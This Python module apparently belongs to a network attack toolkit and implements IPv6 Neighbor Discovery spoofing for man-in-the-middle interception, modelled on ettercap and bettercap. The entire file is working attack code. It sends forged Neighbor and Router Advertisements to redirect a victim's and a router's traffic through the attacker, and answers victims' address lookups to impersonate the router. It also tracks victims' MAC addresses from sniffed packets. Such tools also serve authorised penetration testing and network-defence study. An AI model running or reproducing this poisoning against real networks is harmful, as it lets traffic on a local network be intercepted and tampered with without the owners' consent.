"""NDP (Neighbor Discovery Protocol) spoofing — IPv6 MITM.

Mirrors ettercap's ec_ip6nd_poison.c and bettercap's ndp_spoof module.

Two independent poisoning primitives are used, exactly as the reference tools
do it:

* Neighbor Advertisement — tell a victim that a spoofed IPv6 address (usually
  the router) lives at our MAC. With ``fullduplex`` we also tell the router
  that the victim lives at our MAC, so return traffic comes back through us.
* Router Advertisement — announce ourselves as a default router for a prefix,
  which captures traffic from hosts that have no IPv6 neighbour entry yet.

Both builders live in :mod:`kaizercap.core.wire` and operate on raw bytes, so
the poison loop never touches scapy.
"""

from __future__ import annotations

import threading
import time
from dataclasses import dataclass, field
from typing import Any, Optional

from .. import util
from . import wire
from .events import EventBus, K


@dataclass
class NDPEndpoint:
    ip: str
    mac: str = ""

    def __post_init__(self):
        self.mac = util.mac_norm(self.mac)


@dataclass
class NDPStats:
    ra_sent: int = 0
    na_sent: int = 0
    ns_sent: int = 0
    confirmations: int = 0
    defenders: int = 0
    errors: int = 0
    started: float = field(default_factory=time.time)


class NDPSpoofer:
    """IPv6 NDP spoofing for the MITM path."""

    def __init__(
        self,
        iface_key: str,
        our_ip6: str,
        our_mac: str,
        sender: util.PacketSender,
        bus: EventBus | None = None,
        interval: float = 1.0,
        router_ip6: str = "",
        router_mac: str = "",
        ra_prefix: str = "",
        ra_prefix_len: int = 64,
        ra_router_lifetime: int = 10,
        targets: list[tuple[str, str]] | None = None,
        fullduplex: bool = True,
    ):
        self.iface_key = iface_key
        self.our_ip6 = (our_ip6 or "").split("%", 1)[0]
        self.our_mac = util.mac_norm(our_mac)
        self.sender = sender
        self.bus = bus
        self.interval = max(0.2, float(interval))

        self.router_ip6 = (router_ip6 or "").split("%", 1)[0]
        self.router_mac = util.mac_norm(router_mac)
        self.ra_prefix = (ra_prefix or "").strip()
        self.ra_prefix_len = int(ra_prefix_len)
        self.ra_router_lifetime = int(ra_router_lifetime)
        self.fullduplex = fullduplex

        self.targets: list[NDPEndpoint] = []
        if targets:
            self.set_targets(targets)

        # Neighbour cache learned from traffic: IPv6 -> MAC.
        self.neighbors: dict[str, str] = {}
        self.stats = NDPStats()
        self._thread: Optional[threading.Thread] = None
        self._stop = threading.Event()
        self._lock = threading.RLock()
        self._running = False
        self._defender_seen: set[tuple[str, str]] = set()

    # -- configuration ---------------------------------------------------- #
    def set_targets(self, endpoints: list[tuple[str, str]]) -> None:
        with self._lock:
            self.targets = [
                NDPEndpoint(ip, mac) for ip, mac in endpoints
                if util.is_valid_ipv6(ip)
            ]

    def add_target(self, ip: str, mac: str = "") -> bool:
        with self._lock:
            if not util.is_valid_ipv6(ip):
                return False
            if any(t.ip == ip for t in self.targets):
                return False
            self.targets.append(NDPEndpoint(ip, mac))
            return True

    def remove_target(self, ip: str) -> None:
        with self._lock:
            self.targets = [t for t in self.targets if t.ip != ip]

    def set_router(self, ip6: str, mac: str = "") -> bool:
        if not util.is_valid_ipv6(ip6):
            return False
        with self._lock:
            self.router_ip6 = ip6.split("%", 1)[0]
            if mac:
                self.router_mac = util.mac_norm(mac)
        return True

    def set_ra(self, prefix: str, prefix_len: int = 64, router_lifetime: int = 10) -> bool:
        prefix = (prefix or "").strip()
        if prefix and not util.is_valid_ipv6(prefix.split("/", 1)[0]):
            return False
        with self._lock:
            self.ra_prefix = prefix.split("/", 1)[0]
            self.ra_prefix_len = int(prefix_len)
            self.ra_router_lifetime = int(router_lifetime)
        return True

    # -- lifecycle -------------------------------------------------------- #
    @property
    def running(self) -> bool:
        return self._running and self._thread is not None and self._thread.is_alive()

    def start(self, targets: list[tuple[str, str]] | None = None) -> bool:
        if self.running:
            return False
        if targets:
            self.set_targets(targets)
        if not self.our_ip6:
            self._log("NDP spoofer: interface has no IPv6 address", "error")
            return False
        with self._lock:
            has_work = bool(self.targets or self.ra_prefix)
        if not has_work:
            self._log("NDP spoofer: no victims and no RA prefix", "error")
            return False

        self._stop.clear()
        self.stats = NDPStats(started=time.time())
        self._thread = threading.Thread(target=self._run, name="ndp-spoofer", daemon=True)
        self._running = True
        self._thread.start()
        self._log(
            f"NDP spoofer started: {len(self.targets)} victim(s), "
            f"router={self.router_ip6 or '-'}, RA={'on' if self.ra_prefix else 'off'}",
            "warn",
        )
        self._emit_state(True)
        return True

    def stop(self) -> None:
        self._stop.set()
        t = self._thread
        if t and t.is_alive() and t is not threading.current_thread():
            t.join(timeout=max(3.0, self.interval * 2))
        self._running = False
        self._emit_state(False)
        self._log("NDP spoofer stopped", "info")

    # -- helpers ---------------------------------------------------------- #
    def _log(self, msg: str, level: str = "info") -> None:
        if self.bus:
            self.bus.log(msg, level)

    def _emit_state(self, running: bool) -> None:
        if self.bus:
            self.bus.emit(K.STATE, {"running": running, "what": "ndp"})

    def _send_ra(self) -> bool:
        with self._lock:
            prefix = self.ra_prefix
            prefix_len = self.ra_prefix_len
            lifetime = self.ra_router_lifetime
        if not prefix:
            return False
        try:
            # RFC 4861 requires a link-local source for Router Advertisements;
            # a global source is silently ignored by Windows and Linux hosts.
            src = self.our_ip6
            try:
                import ipaddress
                if not ipaddress.ip_address(src).is_link_local:
                    src = self._linklocal()
            except ValueError:
                src = self._linklocal()
            pkt = wire.build_ndp_ra(
                src_ip=src,
                src_mac=self.our_mac,
                prefix=prefix,
                prefix_len=prefix_len,
                router_lifetime=lifetime,
            )
            if self.sender.send_raw(pkt):
                self.stats.ra_sent += 1
                return True
        except Exception as exc:
            self.stats.errors += 1
            self._log(f"NDP RA send failed: {exc}", "error")
        return False

    def _linklocal(self) -> str:
        """Derive this adapter's link-local address (EUI-64) from its MAC."""
        raw = util.mac_clean(self.our_mac)
        if len(raw) != 12:
            return self.our_ip6
        b = bytes.fromhex(raw)
        iid = bytes([b[0] ^ 0x02]) + b[1:3] + b"\xff\xfe" + b[3:6]
        return "fe80::" + ":".join(f"{iid[i] << 8 | iid[i + 1]:x}"
                                   for i in range(0, 8, 2))

    def _send_na(self, spoof_ip: str, victim_ip: str, victim_mac: str) -> bool:
        if not (spoof_ip and victim_ip and victim_mac):
            return False
        try:
            # The IPv6 source of a Neighbour Advertisement must be the address
            # being advertised (RFC 4861 7.1.2), otherwise it is discarded.
            pkt = wire.build_ndp_na(
                spoof_ip=spoof_ip,
                victim_ip=victim_ip,
                victim_mac=victim_mac,
                sender_ip=spoof_ip,
                sender_mac=self.our_mac,
                router_flag=(spoof_ip == self.router_ip6),
                solicited_flag=True,
                override_flag=True,
            )
            if self.sender.send_raw(pkt):
                self.stats.na_sent += 1
                return True
        except Exception as exc:
            self.stats.errors += 1
            self._log(f"NDP NA send failed: {exc}", "error")
        return False

    def _send_ns(self, target_ip: str) -> bool:
        try:
            pkt = wire.build_ndp_ns(
                target_ip=target_ip,
                sender_ip=self.our_ip6,
                sender_mac=self.our_mac,
            )
            if self.sender.send_raw(pkt):
                self.stats.ns_sent += 1
                return True
        except Exception as exc:
            self.stats.errors += 1
            self._log(f"NDP NS send failed: {exc}", "error")
        return False

    # -- main loop -------------------------------------------------------- #
    def _run(self) -> None:
        try:
            # initial burst so victims are poisoned before the first interval
            for _ in range(3):
                if self._stop.is_set():
                    return
                self._cycle()
                if self._stop.wait(0.2):
                    return

            while not self._stop.is_set():
                self._cycle()
                if self._stop.wait(self.interval):
                    break
        finally:
            self._running = False

    def _cycle(self) -> None:
        with self._lock:
            targets = list(self.targets)
            router_ip = self.router_ip6
            router_mac = self.router_mac or self.neighbors.get(self.router_ip6, "")

        if self.ra_prefix:
            self._send_ra()

        for t in targets:
            victim_mac = t.mac or self.neighbors.get(t.ip, "")
            if not victim_mac:
                # We do not know the victim's MAC yet; solicit it.
                self._send_ns(t.ip)
                continue
            if victim_mac == self.our_mac:
                continue
            if router_ip:
                # victim: "the router's IPv6 is at our MAC"
                self._send_na(router_ip, t.ip, victim_mac)
            if self.fullduplex and router_ip and router_mac:
                # router: "the victim's IPv6 is at our MAC"
                self._send_na(t.ip, router_ip, router_mac)

    # -- packet hook (called from the capture thread) -------------------- #
    def on_packet(self, f: wire.Frame | None) -> None:
        if not f or not self._running:
            return
        if f.l3 != "ipv6":
            return

        src = f.src
        src_mac = f.src_mac_s
        if src and src_mac and src != self.our_ip6:
            self.neighbors[src] = src_mac
            if len(self.neighbors) > 8192:
                # Keep the cache bounded on long captures; the neighbour list
                # is only a hint, it is rebuilt from traffic.
                for key in list(self.neighbors.keys())[:4096]:
                    self.neighbors.pop(key, None)
            if src_mac != self.our_mac:
                with self._lock:
                    for t in self.targets:
                        if not t.mac and t.ip == src:
                            t.mac = src_mac
        if not self.router_mac and self.router_ip6 and src == self.router_ip6 and src_mac:
            self.router_mac = src_mac

        if f.proto != wire.IPPROTO_ICMPV6:
            return
        target_b = f.icmp6_target_b
        if not target_b:
            return
        target = wire.ip6_to_str(target_b)

        if f.icmp6_type == wire.ICMPV6_NS:
            # Someone is resolving an address we impersonate: answer at once.
            spoof = ""
            if target == self.router_ip6:
                spoof = self.router_ip6
            else:
                with self._lock:
                    for t in self.targets:
                        if t.ip == target:
                            spoof = t.ip
                            break
            if spoof and src and src_mac:
                if self._send_na(spoof, src, src_mac):
                    self.stats.confirmations += 1

        elif f.icmp6_type == wire.ICMPV6_NA:
            # A real owner defending its address: report it, do not loop.
            if src_mac != self.our_mac:
                claimed = target == self.router_ip6
                if not claimed:
                    with self._lock:
                        claimed = any(t.ip == target for t in self.targets)
                if claimed:
                    self.stats.defenders += 1
                    key = (src_mac, target)
                    with self._lock:
                        seen = key in self._defender_seen
                        if not seen:
                            self._defender_seen.add(key)
                            if len(self._defender_seen) > 512:
                                self._defender_seen.clear()
                    if self.bus and not seen:
                        self.bus.alert(
                            "NDP defender",
                            f"{src_mac} is announcing {target}",
                            "warn",
                        )

    def describe(self) -> dict[str, Any]:
        with self._lock:
            return {
                "running": self.running,
                "our_ip6": self.our_ip6,
                "router_ip6": self.router_ip6,
                "router_mac": self.router_mac,
                "targets": [{"ip": t.ip, "mac": t.mac} for t in self.targets],
                "ra_prefix": self.ra_prefix,
                "ra_prefix_len": self.ra_prefix_len,
                "fullduplex": self.fullduplex,
                "neighbors": dict(self.neighbors),
                "stats": self.stats.__dict__,
            }


__all__ = ["NDPSpoofer", "NDPEndpoint", "NDPStats"]
